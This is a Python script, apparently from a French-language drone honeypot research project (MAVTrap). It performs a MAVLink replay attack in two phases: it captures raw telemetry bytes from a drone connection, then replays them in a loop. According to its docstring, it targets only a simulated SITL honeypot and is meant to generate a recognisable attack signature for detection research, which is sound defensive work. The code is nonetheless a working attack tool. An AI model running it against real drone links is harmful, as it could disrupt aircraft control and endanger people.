#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
MAVTrap — Generateur d'attaque par REJEU (replay).

Deroulement realiste en deux phases :
  1. CAPTURE : l'attaquant ecoute le canal et enregistre les octets BRUTS
     des vrais messages du drone (telemetrie reelle relayee par le honeypot) ;
  2. REJEU : il renvoie ces memes octets vers le drone, en boucle, pendant
     le reste de la duree.

Signature attendue, distincte des autres classes :
  - des messages de TELEMETRIE (attitude, position...) apparaissent en a2d,
    alors qu'en trafic normal ils ne circulent qu'en d2a ;
  - un SEUL systeme source (celui du drone capture), ce qui le separe du
    spoofing qui en a plusieurs ;
  - une forte REPETITION : la meme sequence capturee revient en boucle,
    produisant des messages identiques et de longues repetitions de MSGID.

PARAMETRAGE :
  --capture-seconds S   duree de la phase de capture (debut du run)
  --speed               original (cadence reelle) | fast (accelere)
  --duration            duree TOTALE du run (capture + rejeu)

Cadre : environnement entierement simule (SITL), aucun systeme reel.

Lancement type :
  python3 attacks/replay_attack.py --conn tcp:127.0.0.1:14560 \
          --capture-seconds 8 --speed original --duration 150
"""

from __future__ import annotations

import argparse
import sys
import time
from pathlib import Path

HERE = Path(__file__).resolve()
PROJECT_ROOT = HERE.parent.parent
sys.path.insert(0, str(PROJECT_ROOT))

import config  # noqa: E402
from pymavlink import mavutil  # noqa: E402

FAST_INTERVAL = 0.003  # cadence acceleree mais bornee (~300 msg/s), pas un flood


def capture_phase(master, seconds: float):
    """Enregistre les octets bruts et les instants des messages recus (d2a)."""
    buffers = []
    times = []
    end = time.time() + seconds
    while time.time() < end:
        msg = master.recv_match(blocking=True, timeout=1.0)
        if msg is None:
            continue
        if msg.get_type() == "BAD_DATA":
            continue
        try:
            buffers.append(msg.get_msgbuf())
            times.append(time.time())
        except Exception:
            continue
    # Delais inter-messages, pour rejouer a la cadence d'origine.
    deltas = [max(0.0, times[i + 1] - times[i]) for i in range(len(times) - 1)]
    return buffers, deltas


def replay_phase(master, buffers, deltas, speed: str, deadline: float) -> int:
    sent = 0
    i = 0
    n = len(buffers)
    while time.time() < deadline:
        try:
            master.write(buffers[i % n])
            sent += 1
        except Exception:
            pass
        if speed == "original" and deltas:
            time.sleep(deltas[i % len(deltas)])
        else:
            time.sleep(FAST_INTERVAL)
        i += 1
    return sent


def main() -> int:
    ap = argparse.ArgumentParser(description="MAVTrap — attaque par rejeu")
    ap.add_argument("--conn", default=config.HONEYPOT_CONNECTION)
    ap.add_argument("--capture-seconds", type=float, default=8.0, dest="capture",
                    help="duree de la phase de capture")
    ap.add_argument("--speed", default="original", choices=["original", "fast"])
    ap.add_argument("--duration", type=float, default=150.0,
                    help="duree totale (capture + rejeu)")
    args = ap.parse_args()

    print("=" * 60)
    print("MAVTrap — attaque par REJEU (replay)")
    print(f"  cible    : {args.conn}  (le honeypot)")
    print(f"  capture  : {args.capture}s   speed : {args.speed}")
    print(f"  duree    : {args.duration}s (totale)")
    print("=" * 60)

    try:
        master = mavutil.mavlink_connection(args.conn)
    except Exception as exc:
        print(f"ECHEC : connexion impossible ({exc}). Honeypot lance ?")
        return 1

    hb = master.wait_heartbeat(timeout=10)
    if hb is not None:
        print(f"[replay] drone leurre detecte (systeme {master.target_system}).")
    else:
        print("[replay] pas de HEARTBEAT, capture quand meme.")

    start = time.time()
    deadline = start + args.duration

    print(f"[replay] phase 1/2 : capture du trafic pendant {args.capture}s...")
    buffers, deltas = capture_phase(master, args.capture)
    print(f"[replay] capture terminee : {len(buffers)} messages enregistres.")
    if len(buffers) < 10:
        print("[replay] ATTENTION : trop peu de messages captures, "
              "le rejeu sera pauvre (SITL et honeypot bien actifs ?).")
        if not buffers:
            return 1

    print("[replay] phase 2/2 : rejeu en boucle de la sequence capturee...")
    sent = replay_phase(master, buffers, deltas, args.speed, deadline)

    print("-" * 60)
    print(f"[replay] rejeu termine : {sent} messages rejoues "
          f"(sequence de {len(buffers)} messages bouclee).")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
